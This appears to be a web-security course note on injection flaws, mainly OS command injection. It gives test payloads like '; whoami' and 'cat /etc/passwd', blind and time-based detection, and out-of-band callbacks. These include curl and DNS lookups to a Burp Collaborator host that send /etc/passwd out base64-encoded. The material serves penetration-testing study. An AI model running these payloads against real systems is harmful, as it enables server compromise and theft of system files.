# Injection Vulnerabilities

## Introduction to Injection Vulnerabilities

Injection vulnerabilities happen when user-supplied data is interpreted as commands or queries by an interpreter — SQL, OS shell, LDAP, XML, template engines, etc.

The root cause is always the same: unsanitized user input flowing into an interpreter that executes it.

### Injection types covered in this course

| Type | Interpreter | Impact |
|---|---|---|
| OS Command Injection | Shell (bash, cmd) | Full server compromise |
| SQL Injection | Database (MySQL, MSSQL, Oracle) | Data theft, auth bypass, RCE |
| XSS | Browser JavaScript engine | Session theft, phishing |
| SSRF | Server's HTTP client | Internal network access |
| XXE | XML parser | File read, SSRF, RCE |
| SSTI | Template engine (Jinja2, Twig) | RCE |

---

# OS Command Injection

## Discovering a Basic Command Injection Vulnerability

OS command injection occurs when a web app passes user input to a system shell command without sanitization.

### Identifying injection points

Features that likely interact with the OS:
- Network utilities (ping, traceroute, nslookup, whois)
- File operations (convert, resize, compress)
- System diagnostics
- Email sending
- PDF generation (wkhtmltopdf, etc.)

### Basic test payloads

```
; whoami
| whoami
&& whoami
|| whoami
`whoami`
$(whoami)
; sleep 5
```

If any returns unexpected output or causes a delay — injection confirmed.

### Example — ping utility

```
# Normal: ping 8.8.8.8
# Attack: 8.8.8.8; whoami
# Or:     8.8.8.8 | id
# Or:     8.8.8.8 && cat /etc/passwd
```

---

## Discovering Blind Command Injection Vulnerabilities

Blind command injection — the command executes but the output isn't returned in the HTTP response. I can only detect it through side effects.

### Time-based detection

```
; sleep 10
& ping -c 10 127.0.0.1
```

If the response takes 10 extra seconds — injection confirmed. The output just isn't visible.

### Out-of-band detection (DNS callback)

```bash
# Inject a DNS lookup for a domain I control
; nslookup MY_UNIQUE_SUBDOMAIN.burpcollaborator.net
; curl http://MY_UNIQUE_SUBDOMAIN.burpcollaborator.net
```

If I see a DNS query or HTTP request arrive at my server — confirmed blind RCE.

In Burp: use Burp Collaborator to get a unique subdomain and monitor for callbacks.

---

## Discovering Asynchronous Blind Command Injection Vulnerabilities

Asynchronous blind injection — the command runs in a background process. The HTTP response returns immediately (no delay), but the command executes later.

This means time-based detection doesn't work directly.

### How to detect asynchronous injection

```bash
# Write to a file — check if the file appears later
; echo "pwned" > /var/www/html/pwned.txt
# Then visit: http://targetsite.com/pwned.txt

# Or use an out-of-band callback with a delay
; (sleep 30 && curl http://MY_SERVER/callback)&
# The curl fires 30 seconds later — visible in my server logs even though the HTTP response was instant
```

The callback approach is the most reliable for async blind injection.

---

## Using Burp Collaborator to Exploit Asynchronous Blind Command Injection

Burp Collaborator is a service that provides unique subdomains and monitors for DNS, HTTP, and SMTP interactions.

### Setup

```
Burp → Burp Collaborator client
→ Copy to clipboard (gives a unique subdomain like: xxxx.burpcollaborator.net)
```

### Inject the callback payload

```
; nslookup xxxx.burpcollaborator.net
; curl http://xxxx.burpcollaborator.net/`whoami`
; curl "http://xxxx.burpcollaborator.net/$(cat /etc/passwd | base64)"
```

### Check for interactions

```
Burp Collaborator → Poll now
```

If a DNS lookup or HTTP request appears — confirmed RCE. The `whoami` or base64 output may appear in the request path.

### Exfiltrating data via DNS

```bash
; host $(cat /etc/passwd | base64 | tr -d '\n' | cut -c1-50).xxxx.burpcollaborator.net
# DNS subdomain carries the exfiltrated data
```

DNS has length limits (~63 chars per label) — use `cut` to chunk large outputs.

---


_@kayShahbaaz (kayn0x)_
